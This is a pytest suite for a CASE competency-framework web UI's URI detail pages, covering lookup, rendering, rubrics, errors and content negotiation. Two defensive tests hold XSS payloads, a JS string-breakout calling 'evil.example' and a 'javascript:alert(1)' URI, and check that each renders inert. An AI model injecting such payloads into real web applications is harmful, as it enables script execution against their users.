"""Tests for Web UI: URI detail page (Issue #38)."""

import uuid
from datetime import datetime, timezone
from html.parser import HTMLParser

import pytest
from sqlalchemy.ext.asyncio import AsyncSession

from src.models.cf_association import CFAssociation
from src.models.cf_association_grouping import CFAssociationGrouping
from src.models.cf_concept import CFConcept
from src.models.cf_document import CFDocument
from src.models.cf_item import CFItem
from src.models.cf_item_type import CFItemType
from src.models.cf_license import CFLicense
from src.models.cf_rubric import CFRubric
from src.models.cf_rubric_criterion import CFRubricCriterion
from src.models.cf_rubric_criterion_level import CFRubricCriterionLevel
from src.models.cf_subject import CFSubject
from src.models.tenant import Tenant
from src.services import uri_service

NOW = datetime(2025, 1, 1, tzinfo=timezone.utc)


class _CopyMarkup(HTMLParser):
    """Collects what the copy-button tests look at: the <body> attributes, the
    attributes of each copy button, and the inline script source."""

    def __init__(self, html: str):
        super().__init__()
        self.body: dict[str, str | None] | None = None
        self.buttons: list[dict[str, str | None]] = []
        self.script = ""
        self._in_script = False
        self.feed(html)
        self.close()

    def handle_starttag(self, tag, attrs):
        attributes = dict(attrs)
        if tag == "body":
            self.body = attributes
        elif tag == "button" and "copy-btn" in (attributes.get("class") or "").split():
            self.buttons.append(attributes)
        self._in_script = tag == "script"

    def handle_endtag(self, tag):
        if tag == "script":
            self._in_script = False

    def handle_data(self, data):
        if self._in_script:
            self.script += data

    @property
    def icon_button_titles(self) -> set[str | None]:
        """Titles of the icon-only buttons. Header chips are left out: their
        title is the value being copied, not a translated label."""
        return {b.get("title") for b in self.buttons if b.get("title") != b.get("data-copy")}


# ---------------------------------------------------------------------------
# Service tests
# ---------------------------------------------------------------------------


class TestFindResource:
    async def test_finds_cf_item(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="u",
            full_statement="stmt",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            ident,
        )
        assert result is not None
        assert result.resource_type == "CFItem"
        assert result.doc is not None

    async def test_finds_cf_document(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            sample_document.identifier,
        )
        assert result is not None
        assert result.resource_type == "CFDocument"

    async def test_finds_cf_association(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        assoc = CFAssociation(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="u",
            association_type="isChildOf",
            origin_node_uri="ou",
            origin_node_identifier=str(uuid.uuid4()),
            destination_node_uri="du",
            destination_node_identifier=str(uuid.uuid4()),
            last_change_date_time=NOW,
        )
        db_session.add(assoc)
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            ident,
        )
        assert result is not None
        assert result.resource_type == "CFAssociation"
        assert result.doc is not None

    async def test_finds_lookup_item_type(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
    ):
        ident = uuid.uuid4()
        it = CFItemType(
            tenant_id=tenant.id,
            identifier=ident,
            uri="u",
            title="Standard",
            last_change_date_time=NOW,
        )
        db_session.add(it)
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            ident,
        )
        assert result is not None
        assert result.resource_type == "CFItemType"

    async def test_finds_lookup_subject(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
    ):
        ident = uuid.uuid4()
        db_session.add(
            CFSubject(
                tenant_id=tenant.id,
                identifier=ident,
                uri="u",
                title="Math",
                last_change_date_time=NOW,
            )
        )
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            ident,
        )
        assert result.resource_type == "CFSubject"

    async def test_finds_lookup_concept(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
    ):
        ident = uuid.uuid4()
        db_session.add(
            CFConcept(
                tenant_id=tenant.id,
                identifier=ident,
                uri="u",
                title="Algebra",
                last_change_date_time=NOW,
            )
        )
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            ident,
        )
        assert result.resource_type == "CFConcept"

    async def test_finds_lookup_license(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
    ):
        ident = uuid.uuid4()
        db_session.add(
            CFLicense(
                tenant_id=tenant.id,
                identifier=ident,
                uri="u",
                title="MIT",
                last_change_date_time=NOW,
            )
        )
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            ident,
        )
        assert result.resource_type == "CFLicense"

    async def test_finds_lookup_grouping(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
    ):
        ident = uuid.uuid4()
        db_session.add(
            CFAssociationGrouping(
                tenant_id=tenant.id,
                identifier=ident,
                uri="u",
                title="Group A",
                last_change_date_time=NOW,
            )
        )
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            ident,
        )
        assert result.resource_type == "CFAssociationGrouping"

    async def test_finds_cf_rubric(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="u",
            title="Test Rubric",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(db_session, tenant.id, ident)
        assert result is not None
        assert result.resource_type == "CFRubric"
        assert result.doc is not None

    async def test_finds_cf_rubric_criterion(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            title="R",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()

        crit_ident = uuid.uuid4()
        criterion = CFRubricCriterion(
            cf_rubric_id=rubric.id,
            identifier=crit_ident,
            uri="u",
            category="Quality",
            last_change_date_time=NOW,
        )
        db_session.add(criterion)
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(db_session, tenant.id, crit_ident)
        assert result is not None
        assert result.resource_type == "CFRubricCriterion"
        assert result.doc is not None

    async def test_finds_cf_rubric_criterion_level(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            title="R",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()

        criterion = CFRubricCriterion(
            cf_rubric_id=rubric.id,
            identifier=uuid.uuid4(),
            uri="u",
            last_change_date_time=NOW,
        )
        db_session.add(criterion)
        await db_session.flush()

        level_ident = uuid.uuid4()
        level = CFRubricCriterionLevel(
            cf_rubric_criterion_id=criterion.id,
            identifier=level_ident,
            uri="u",
            quality="Excellent",
            score=5.0,
            last_change_date_time=NOW,
        )
        db_session.add(level)
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(db_session, tenant.id, level_ident)
        assert result is not None
        assert result.resource_type == "CFRubricCriterionLevel"
        assert result.doc is not None

    async def test_not_found(self, db_session: AsyncSession, tenant: Tenant):
        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            uuid.UUID("99999999-9999-9999-9999-999999999999"),
        )
        assert result is None

    async def test_item_priority_over_document(
        self,
        db_session: AsyncSession,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """CFItem is found before CFDocument with the same identifier."""
        shared_ident = sample_document.identifier
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=shared_ident,
            uri="u",
            full_statement="item",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        result = await uri_service.find_resource_by_identifier(
            db_session,
            tenant.id,
            shared_ident,
        )
        assert result.resource_type == "CFItem"


# ---------------------------------------------------------------------------
# Router tests
# ---------------------------------------------------------------------------


class TestUriDetailPage:
    async def test_cf_item_page(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="https://example.com/item",
            full_statement="The full statement",
            human_coding_scheme="A-1",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        assert "The full statement" in resp.text
        assert "A-1" in resp.text
        assert "ツリーで表示" in resp.text
        assert str(sample_document.identifier) in resp.text

    async def test_cf_document_page(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(f"/{tenant.id}/uri/{sample_document.identifier}")
        assert resp.status_code == 200
        assert sample_document.title in resp.text
        assert "ツリーで表示" in resp.text
        assert "CFPackage API" in resp.text

    async def test_copy_button_does_not_inline_value_xss(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """Copy buttons must not interpolate values into inline JS. A malicious
        association node identifier (a String column, attacker-controllable via
        CFPackage import) with a JS-string-breakout payload must not produce an
        executable onclick — the value belongs in an autoescaped data-copy attr."""
        ident = uuid.uuid4()
        payload = "x'); fetch('//evil.example'); ('"
        assoc = CFAssociation(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="https://example.com/assoc",
            association_type="isRelatedTo",
            origin_node_identifier="o",
            origin_node_uri="https://example.com/o",
            destination_node_identifier=payload,
            destination_node_uri="https://example.com/d",
            last_change_date_time=NOW,
        )
        db_session.add(assoc)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        # No inline clipboard JS carrying a value at all.
        assert "writeText('" not in resp.text
        # The breakout sequence must not appear unescaped (autoescape turns the
        # single quote into &#39; inside the data-copy attribute).
        assert "'); fetch(" not in resp.text
        assert "fetch(&#39;//evil.example&#39;)" in resp.text  # rendered, but inert

    @pytest.mark.parametrize(
        ("lang", "copy", "done", "failed"),
        [
            ("en", "Copy", "Copied", "Copy failed"),
            ("ja", "コピー", "コピーしました", "コピーに失敗しました"),
        ],
    )
    async def test_copy_button_labels_follow_ui_language(
        self,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
        lang: str,
        copy: str,
        done: str,
        failed: str,
    ):
        """The button title is translated in full pages and HTMX fragments; the
        outcome messages reach the script through <body> data attributes."""
        headers = {"Accept-Language": lang}
        ident = sample_document.identifier
        tree_url = f"/{tenant.id}/cftree/doc/{ident}"

        def assert_outcome_labels(page: _CopyMarkup):
            assert page.body is not None
            assert page.body.get("data-copy-done-label") == done
            assert page.body.get("data-copy-failed-label") == failed
            # There is no JS test runner, so check the source: the script reads
            # the labels from <body> and hard-codes no wording of its own.
            assert "document.body.dataset.copyDoneLabel" in page.script
            assert "document.body.dataset.copyFailedLabel" in page.script
            for wording in ("Copied", "Copy failed", done, failed):
                assert wording not in page.script

        for url in (f"/{tenant.id}/uri/{ident}", tree_url):
            resp = await db_client.get(url, headers=headers)
            assert resp.status_code == 200
            page = _CopyMarkup(resp.text)
            assert page.icon_button_titles == {copy}
            assert_outcome_labels(page)

        resp = await db_client.get(f"{tree_url}/document", headers=headers)
        assert resp.status_code == 200
        fragment = _CopyMarkup(resp.text)
        assert fragment.body is None
        assert fragment.icon_button_titles == {copy}

        # Pages without copy buttons share base.html and must render too.
        for url, status in (("/", 200), (f"/{tenant.id}/", 200), (f"/{tenant.id}/uri/{uuid.uuid4()}", 404)):
            resp = await db_client.get(url, headers=headers)
            assert resp.status_code == status
            assert_outcome_labels(_CopyMarkup(resp.text))

    async def test_cf_item_extensions_rendered(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """Free-form `extensions` are rendered on the detail page, dispatching
        on JSON type: nested object, scalar-array chips, and http(s) link."""
        ident = uuid.uuid4()
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="https://example.com/item",
            full_statement="Item with extensions",
            last_change_date_time=NOW,
            depth=0,
            extensions={
                "skillType": "competence",
                "altLabels": {"fr": "aptitude"},
                "broaderUris": ["uri:a", "uri:b"],
                "source": "https://example.org/skill/123",
            },
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        # Section label (ja locale) + keys + values across the type variants.
        assert "拡張データ" in resp.text
        assert "skillType" in resp.text
        assert "competence" in resp.text
        assert "altLabels" in resp.text and "aptitude" in resp.text  # nested object
        assert "uri:a" in resp.text and "uri:b" in resp.text  # scalar-array chips
        # http(s) value becomes a clickable link
        assert 'href="https://example.org/skill/123"' in resp.text

    async def test_extensions_absent_when_empty(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """No extensions section is emitted when the field is null/empty."""
        ident = uuid.uuid4()
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="https://example.com/item2",
            full_statement="Item without extensions",
            last_change_date_time=NOW,
            depth=0,
            extensions=None,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        assert "拡張データ" not in resp.text

    async def test_extensions_falsy_scalar_shown(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """A present-but-falsy scalar (0 / false) is shown as text, not hidden.

        Assertions tie the key cell to the value span so they can't be satisfied
        by incidental "0"/"false" substrings elsewhere in the HTML (CSS, etc.).
        """
        for raw, key, value_html in (
            ({"flag": False}, "flag", ">false</span>"),
            ({"count": 0}, "count", ">0</span>"),
        ):
            ident = uuid.uuid4()
            item = CFItem(
                tenant_id=tenant.id,
                cf_document_id=sample_document.id,
                identifier=ident,
                uri=f"https://example.com/{ident}",
                full_statement="Item with falsy extension value",
                last_change_date_time=NOW,
                depth=0,
                extensions=raw,
            )
            db_session.add(item)
            await db_session.flush()

            resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
            assert resp.status_code == 200
            assert "拡張データ" in resp.text
            assert f">{key}</div>" in resp.text  # key cell
            assert value_html in resp.text  # value span

    async def test_cf_document_extensions_variants_rendered(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
    ):
        """CFDocument shows extensions plus container-level
        package_extensions / definitions_extensions as separate sections."""
        ident = uuid.uuid4()
        doc = CFDocument(
            tenant_id=tenant.id,
            identifier=ident,
            uri=f"https://example.com/doc/{ident}",
            title="Doc with container extensions",
            last_change_date_time=NOW,
            extensions={"docKey": "docVal"},
            package_extensions={"pkgKey": "pkgVal"},
            definitions_extensions={"defKey": "defVal"},
        )
        db_session.add(doc)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        # Three distinct section labels (ja locale).
        assert "拡張データ" in resp.text
        assert "パッケージ拡張データ" in resp.text
        assert "定義拡張データ" in resp.text
        # Each section's value.
        assert "docVal" in resp.text
        assert "pkgVal" in resp.text
        assert "defVal" in resp.text

    async def test_cf_association_page(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        assoc = CFAssociation(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="https://example.com/assoc",
            association_type="isRelatedTo",
            origin_node_uri="https://example.com/origin",
            origin_node_identifier=str(uuid.uuid4()),
            origin_node_title="Origin Title",
            destination_node_uri="https://example.com/dest",
            destination_node_identifier=str(uuid.uuid4()),
            destination_node_title="Dest Title",
            destination_node_target_type="CFItem",
            last_change_date_time=NOW,
        )
        db_session.add(assoc)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        assert "isRelatedTo" in resp.text
        assert "Origin Title" in resp.text
        assert "Dest Title" in resp.text
        assert "CFItem" in resp.text  # targetType value

    async def test_lookup_page(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
    ):
        ident = uuid.uuid4()
        it = CFItemType(
            tenant_id=tenant.id,
            identifier=ident,
            uri="https://example.com/type",
            title="Knowledge",
            type_code="KN",
            last_change_date_time=NOW,
        )
        db_session.add(it)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        assert "Knowledge" in resp.text
        assert "KN" in resp.text
        assert "CFItemType" in resp.text  # badge

    async def test_html_title_item(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        stmt = "A" * 60
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            full_statement=stmt,
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{item.identifier}")
        assert f"<title>{stmt[:50]} - Compeito</title>" in resp.text

    async def test_html_title_document(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(f"/{tenant.id}/uri/{sample_document.identifier}")
        assert f"<title>{sample_document.title} - Compeito</title>" in resp.text

    async def test_cache_control(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(f"/{tenant.id}/uri/{sample_document.identifier}")
        assert resp.headers["cache-control"] == "public, max-age=3600"

    async def test_breadcrumb(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(f"/{tenant.id}/uri/{sample_document.identifier}")
        assert "テナント一覧" in resp.text
        assert tenant.name in resp.text

    async def test_cf_rubric_page_with_table(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """CFRubric page renders table format when levels have position."""
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="https://example.com/rubric",
            title="Test Rubric",
            description="A test rubric",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()

        criterion = CFRubricCriterion(
            cf_rubric_id=rubric.id,
            identifier=uuid.uuid4(),
            uri="u",
            category="Quality",
            description="Criterion desc",
            weight=1.5,
            position=1,
            last_change_date_time=NOW,
        )
        db_session.add(criterion)
        await db_session.flush()

        level = CFRubricCriterionLevel(
            cf_rubric_criterion_id=criterion.id,
            identifier=uuid.uuid4(),
            uri="u",
            quality="Excellent",
            score=5.0,
            description="Outstanding work",
            feedback="Great job",
            position=1,
            last_change_date_time=NOW,
        )
        db_session.add(level)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{rubric.identifier}")
        assert resp.status_code == 200
        assert "Test Rubric" in resp.text
        assert "CFRubric" in resp.text  # badge
        assert "Quality" in resp.text  # criterion category
        assert "Excellent" in resp.text  # level quality in header
        assert "Outstanding work" in resp.text  # level description in cell
        assert "<table" in resp.text  # table format rendered

    async def test_cf_rubric_page_list_fallback(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """CFRubric page renders list format when levels have no position."""
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="https://example.com/rubric",
            title="Rubric No Position",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()

        criterion = CFRubricCriterion(
            cf_rubric_id=rubric.id,
            identifier=uuid.uuid4(),
            uri="u",
            category="Cat",
            last_change_date_time=NOW,
        )
        db_session.add(criterion)
        await db_session.flush()

        level = CFRubricCriterionLevel(
            cf_rubric_criterion_id=criterion.id,
            identifier=uuid.uuid4(),
            uri="u",
            quality="Good",
            position=None,
            last_change_date_time=NOW,
        )
        db_session.add(level)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{rubric.identifier}")
        assert resp.status_code == 200
        assert "Cat" in resp.text
        assert "Good" in resp.text
        assert "<table" not in resp.text  # list fallback, no table

    async def test_cf_rubric_criterion_page(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            title="Parent Rubric",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()

        crit_ident = uuid.uuid4()
        criterion = CFRubricCriterion(
            cf_rubric_id=rubric.id,
            identifier=crit_ident,
            uri="https://example.com/crit",
            category="Knowledge",
            description="Criterion desc",
            weight=2.0,
            last_change_date_time=NOW,
        )
        db_session.add(criterion)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{crit_ident}")
        assert resp.status_code == 200
        assert "CFRubricCriterion" in resp.text  # badge
        assert "Knowledge" in resp.text
        assert "Parent Rubric" in resp.text  # parent rubric link

    async def test_cf_rubric_criterion_level_page(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        rubric = CFRubric(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="u",
            title="R",
            last_change_date_time=NOW,
        )
        db_session.add(rubric)
        await db_session.flush()

        criterion = CFRubricCriterion(
            cf_rubric_id=rubric.id,
            identifier=uuid.uuid4(),
            uri="u",
            category="ParentCrit",
            last_change_date_time=NOW,
        )
        db_session.add(criterion)
        await db_session.flush()

        level_ident = uuid.uuid4()
        level = CFRubricCriterionLevel(
            cf_rubric_criterion_id=criterion.id,
            identifier=level_ident,
            uri="https://example.com/level",
            quality="Excellent",
            score=5.0,
            description="Level desc",
            feedback="Good feedback",
            last_change_date_time=NOW,
        )
        db_session.add(level)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{level_ident}")
        assert resp.status_code == 200
        assert "CFRubricCriterionLevel" in resp.text  # badge
        assert "Excellent" in resp.text
        assert "5.0" in resp.text
        assert "ParentCrit" in resp.text  # parent criterion link


class TestDetailInfoHierarchy:
    """The detail card leads with the resource name as its heading and pushes
    identifier / permalink / API URLs into the muted technical section at the
    bottom; copy chips in the header keep one-click copy access."""

    async def test_cf_item_name_is_card_heading(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="https://example.com/item",
            full_statement="Hierarchy statement",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        # fullStatement is the card heading, not a labeled field
        assert ">Hierarchy statement</h2>" in resp.text
        # heading comes before the technical section
        assert resp.text.index("<h2") < resp.text.index("技術情報")

    async def test_cf_item_header_copy_chips(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="https://example.com/item",
            full_statement="Chip statement",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        # identifier is copyable from the header chip AND the technical section
        assert resp.text.count(f'data-copy="{ident}"') >= 2
        # permalink / API URLs likewise appear as chips + technical fields
        assert resp.text.count(f"/ims/case/v1p1/CFItems/{ident}") >= 2
        # the CASE uri (external-import original, distinct from the permalink)
        # is shown in the technical section
        assert "https://example.com/item" in resp.text

    async def test_cf_document_name_is_card_heading(
        self,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(f"/{tenant.id}/uri/{sample_document.identifier}")
        assert resp.status_code == 200
        assert f">{sample_document.title}</h2>" in resp.text
        assert "技術情報" in resp.text

    async def test_cf_association_heading_summarizes_nodes(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        ident = uuid.uuid4()
        assoc = CFAssociation(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=ident,
            uri="https://example.com/assoc",
            association_type="isRelatedTo",
            origin_node_identifier="origin-id",
            origin_node_title="Origin Node",
            origin_node_uri="https://example.com/o",
            destination_node_identifier="dest-id",
            destination_node_title="Destination Node",
            destination_node_uri="https://example.com/d",
            last_change_date_time=NOW,
        )
        db_session.add(assoc)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{ident}")
        assert resp.status_code == 200
        # heading reads "origin → destination" before the node detail blocks
        assert resp.text.index("Origin Node") < resp.text.index("技術情報")
        assert "→" in resp.text
        # every type gets a permalink copy chip in the header
        assert f'data-copy="http://test/{tenant.id}/uri/{ident}"' in resp.text


class TestUriDetailErrors:
    async def test_non_uuid_tenant_falls_back_to_slug_404(self, db_client):
        """A non-UUID tenant segment is interpreted as a slug; unknown slug → 404."""
        resp = await db_client.get("/bad/uri/aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa")
        assert resp.status_code == 404

    async def test_missing_tenant_404(self, db_client):
        resp = await db_client.get(
            "/99999999-9999-9999-9999-999999999999/uri/aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa",
        )
        assert resp.status_code == 404

    async def test_invalid_resource_uuid_400(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
    ):
        resp = await db_client.get(f"/{tenant.id}/uri/not-uuid")
        assert resp.status_code == 400
        assert "リクエストが不正です" in resp.text

    async def test_resource_not_found_404(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
    ):
        resp = await db_client.get(
            f"/{tenant.id}/uri/99999999-9999-9999-9999-999999999999",
        )
        assert resp.status_code == 404

    async def test_error_no_cache_control(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
    ):
        resp = await db_client.get(f"/{tenant.id}/uri/bad-uuid")
        assert "cache-control" not in resp.headers


class TestUriSecurityUrls:
    async def test_https_url_is_code(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(f"/{tenant.id}/uri/{sample_document.identifier}")
        # URLs should be rendered as <code> text (not clickable links)
        # Check that permalink and API URLs are present (labels are i18n'd)
        assert f"/uri/{sample_document.identifier}" in resp.text
        assert f"/ims/case/v1p1/CFPackages/{sample_document.identifier}" in resp.text

    async def test_javascript_url_not_linkified(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        """A DB uri with a javascript: scheme must never be linkified. The CASE
        uri is displayed in the technical section as inert <code> text (the
        plain-text rule for non-http(s) schemes), never as an href."""
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="javascript:alert(1)",
            full_statement="test",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(f"/{tenant.id}/uri/{item.identifier}")
        assert 'href="javascript:' not in resp.text
        # shown, but only as code text (copy button data-copy attr + <code>)
        assert "<code" in resp.text
        assert "javascript:alert(1)" in resp.text


class TestUriContentNegotiation:
    """Accept-based content negotiation on /uri/{uuid} (Issue #151)."""

    async def test_json_accept_redirects_document(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(
            f"/{tenant.id}/uri/{sample_document.identifier}",
            headers={"Accept": "application/json"},
        )
        assert resp.status_code == 303
        assert resp.headers["location"] == (f"/{tenant.id}/ims/case/v1p1/CFDocuments/{sample_document.identifier}")

    async def test_json_accept_redirects_item(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        item = CFItem(
            tenant_id=tenant.id,
            cf_document_id=sample_document.id,
            identifier=uuid.uuid4(),
            uri="https://example.com/item",
            full_statement="Some statement",
            last_change_date_time=NOW,
            depth=0,
        )
        db_session.add(item)
        await db_session.flush()

        resp = await db_client.get(
            f"/{tenant.id}/uri/{item.identifier}",
            headers={"Accept": "application/json"},
        )
        assert resp.status_code == 303
        assert resp.headers["location"] == (f"/{tenant.id}/ims/case/v1p1/CFItems/{item.identifier}")

    async def test_jsonld_accept_redirects(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
        sample_document: CFDocument,
    ):
        resp = await db_client.get(
            f"/{tenant.id}/uri/{sample_document.identifier}",
            headers={"Accept": "application/ld+json"},
        )
        assert resp.status_code == 303

    async def test_lookup_resource_redirects(
        self,
        db_session: AsyncSession,
        db_client,
        tenant: Tenant,
    ):
        item_type = CFItemType(
            tenant_id=tenant.id,
            identifier=uuid.uuid4(),
            uri="https://example.com/type",
            title="Knowledge",
            type_code="KN",
            last_change_date_time=NOW,
        )
        db_session.add(item_type)
        await db_session.flush()

        resp = await db_client.get(
            f"/{tenant.id}/uri/{item_type.identifier}",
            headers={"Accept": "application/json"},
        )
        assert resp.status_code == 303
